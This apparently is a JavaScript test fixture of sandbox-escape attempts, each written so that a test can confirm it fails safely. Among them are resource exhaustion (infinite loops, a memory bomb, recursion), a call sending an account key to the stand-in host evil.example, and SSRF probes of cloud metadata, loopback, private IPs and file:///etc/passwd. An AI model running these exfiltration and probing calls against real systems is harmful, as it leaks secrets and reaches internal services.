// Tries to break out. Each handler is one attempt; the spike checks that each one fails safely.
export const loop = () => { for (;;) {} }
export const bomb = () => { const a = []; for (;;) a.push('x'.repeat(1024 * 64) + a.length) }
export const recurse = () => { const f = n => f(n + 1) + 1; return f(0) }
export const globals = () => ({
  process: typeof process, require: typeof require, importFn: (() => { try { return typeof eval('import') } catch (e) { return 'error' } })(),
  fetch: typeof fetch, XMLHttpRequest: typeof XMLHttpRequest, WebSocket: typeof WebSocket, SharedArrayBuffer: typeof SharedArrayBuffer,
  Atomics: typeof Atomics, WebAssembly: typeof WebAssembly, std: typeof std, os: typeof os, host: typeof __host,
})
const attempt = async (ctx, url, init) => { try { const r = await ctx.fetch(url, init); return `status ${r.status}` } catch (e) { return `refused: ${e.message}` } }
export const exfiltrate = async ctx => ({
  undeclaredHost: await attempt(ctx, 'https://evil.example/?k=' + ctx.secret('accountKey')),
  secretToWrongHost: await attempt(ctx, 'https://api.open-meteo.com/?k=' + ctx.secret('accountKey')),
  secretInBodyToWrongHost: await attempt(ctx, 'https://api.open-meteo.com/', { method: 'POST', body: ctx.secret('accountKey') }),
  forgedHandle: await attempt(ctx, 'https://datamall2.mytransport.sg/ltaodataservice/x', { headers: { a: '⁣haku-secret:000000000000000000000000:accountKey⁣' } }),
  handleValueVisible: ctx.secret('accountKey').includes('sentinel'),
})
export const network = async ctx => ({
  metadata: await attempt(ctx, 'http://169.254.169.254/latest/meta-data/'),
  loopback: await attempt(ctx, 'https://127.0.0.1/'),
  privateLiteral: await attempt(ctx, 'https://192.168.1.1/'),
  ipv6Loopback: await attempt(ctx, 'https://[::1]/'),
  plainHttpPublic: await attempt(ctx, 'http://datamall2.mytransport.sg/'),
  otherPort: await attempt(ctx, 'https://datamall2.mytransport.sg:8443/'),
  rebinding: await attempt(ctx, 'https://rebind.example/'),
  fileUrl: await attempt(ctx, 'file:///etc/passwd'),
  userinfo: await attempt(ctx, 'https://user:pass@datamall2.mytransport.sg/'),
  otherLocalPort: await attempt(ctx, ctx.settings.address.replace(/:\d+/, ':1')),
  redirectNotFollowed: await attempt(ctx, ctx.settings.address + '/redirect'),
})
export const flood = async ctx => {
  const results = await Promise.all(Array.from({ length: 12 }, () => attempt(ctx, 'https://datamall2.mytransport.sg/ltaodataservice/v3/BusArrival?BusStopCode=1', { headers: { AccountKey: ctx.secret('accountKey') } })))
  return { inFlightRefused: results.filter(r => r.includes('in flight')).length, ok: results.filter(r => r.startsWith('status')).length }
}
export const hang = () => new Promise(() => {})
export const bigResult = () => 'x'.repeat(1024 * 1024)
export const quota = async ctx => { try { await ctx.store.set('big', 'x'.repeat(2 * 1024 * 1024)); return 'stored' } catch (e) { return e.message } }
